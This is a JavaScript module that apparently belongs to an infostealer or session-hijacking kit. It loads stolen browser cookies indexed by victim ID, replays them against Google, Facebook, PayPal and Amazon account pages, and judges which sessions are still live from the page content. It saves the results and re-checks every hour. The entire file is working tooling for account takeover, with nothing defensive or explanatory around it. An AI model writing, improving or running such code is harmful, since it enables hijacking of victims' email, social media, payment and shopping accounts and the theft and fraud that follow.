const fs = require('fs');
const path = require('path');
const https = require('https');
const http = require('http');

class SessionValidator {
    constructor() {
        this.dataDir = path.join(__dirname, '../../data-storage');
    }
    
    async validateAllSessions() {
        const activeSessionsPath = path.join(this.dataDir, 'sessions/active-cookies.json');
        
        try {
            const activeSessions = JSON.parse(fs.readFileSync(activeSessionsPath, 'utf8'));
            const results = {};
            
            for (const [victimId, sessionData] of Object.entries(activeSessions)) {
                results[victimId] = await this.validateVictimSessions(victimId, sessionData);
            }
            
            this.saveValidationResults(results);
            return results;
            
        } catch (error) {
            console.error('Error validating sessions:', error);
            return {};
        }
    }
    
    async validateVictimSessions(victimId, sessionData) {
        const validationResults = {
            victimId,
            validatedAt: new Date().toISOString(),
            sessions: {}
        };
        
        const valuableSessions = sessionData.valuableSessions || {};
        
        for (const [domain, cookies] of Object.entries(valuableSessions)) {
            validationResults.sessions[domain] = await this.validateDomainSession(domain, cookies);
        }
        
        return validationResults;
    }
    
    async validateDomainSession(domain, cookies) {
        const testUrls = {
            'google': 'https://myaccount.google.com',
            'facebook': 'https://facebook.com',
            'paypal': 'https://www.paypal.com',
            'amazon': 'https://amazon.com'
        };
        
        const url = testUrls[domain];
        if (!url) return { valid: false, error: 'No test URL configured' };
        
        try {
            const isValid = await this.testSessionWithCookies(url, cookies);
            return {
                valid: isValid,
                testedAt: new Date().toISOString(),
                cookiesTested: Object.keys(cookies).length
            };
        } catch (error) {
            return {
                valid: false,
                error: error.message,
                testedAt: new Date().toISOString()
            };
        }
    }
    
    testSessionWithCookies(url, cookies) {
        return new Promise((resolve, reject) => {
            const cookieString = Object.entries(cookies)
                .map(([name, value]) => `${name}=${value}`)
                .join('; ');
            
            const options = {
                method: 'GET',
                headers: {
                    'Cookie': cookieString,
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                }
            };
            
            const protocol = url.startsWith('https') ? https : http;
            
            const req = protocol.request(url, options, (res) => {
                let data = '';
                
                res.on('data', (chunk) => {
                    data += chunk;
                });
                
                res.on('end', () => {
                    // Check if session is valid based on response
                    const isValid = this.checkSessionValidity(url, res.statusCode, data);
                    resolve(isValid);
                });
            });
            
            req.on('error', (error) => {
                reject(error);
            });
            
            req.setTimeout(10000, () => {
                req.destroy();
                reject(new Error('Request timeout'));
            });
            
            req.end();
        });
    }
    
    checkSessionValidity(url, statusCode, responseBody) {
        // Simple heuristics to check if session is valid
        if (statusCode === 200) {
            if (url.includes('google.com') && responseBody.includes('My Account')) {
                return true;
            }
            if (url.includes('facebook.com') && responseBody.includes('home_icon')) {
                return true;
            }
            if (url.includes('paypal.com') && responseBody.includes('My PayPal')) {
                return true;
            }
            if (url.includes('amazon.com') && responseBody.includes('Your Account')) {
                return true;
            }
        }
        
        return false;
    }
    
    saveValidationResults(results) {
        const resultsPath = path.join(this.dataDir, 'sessions/validation-results.json');
        fs.writeFileSync(resultsPath, JSON.stringify(results, null, 2));
        
        // Update active sessions with validation status
        this.updateSessionValidity(results);
    }
    
    updateSessionValidity(validationResults) {
        const activeSessionsPath = path.join(this.dataDir, 'sessions/active-cookies.json');
        
        try {
            const activeSessions = JSON.parse(fs.readFileSync(activeSessionsPath, 'utf8'));
            
            Object.entries(validationResults).forEach(([victimId, results]) => {
                if (activeSessions[victimId]) {
                    activeSessions[victimId].validationResults = results;
                    activeSessions[victimId].lastValidated = new Date().toISOString();
                }
            });
            
            fs.writeFileSync(activeSessionsPath, JSON.stringify(activeSessions, null, 2));
            
        } catch (error) {
            console.error('Error updating session validity:', error);
        }
    }
    
    // Auto-validate sessions every hour
    startAutoValidation() {
        setInterval(() => {
            this.validateAllSessions();
        }, 60 * 60 * 1000); // 1 hour
        
        // Initial validation
        this.validateAllSessions();
    }
}

module.exports = SessionValidator;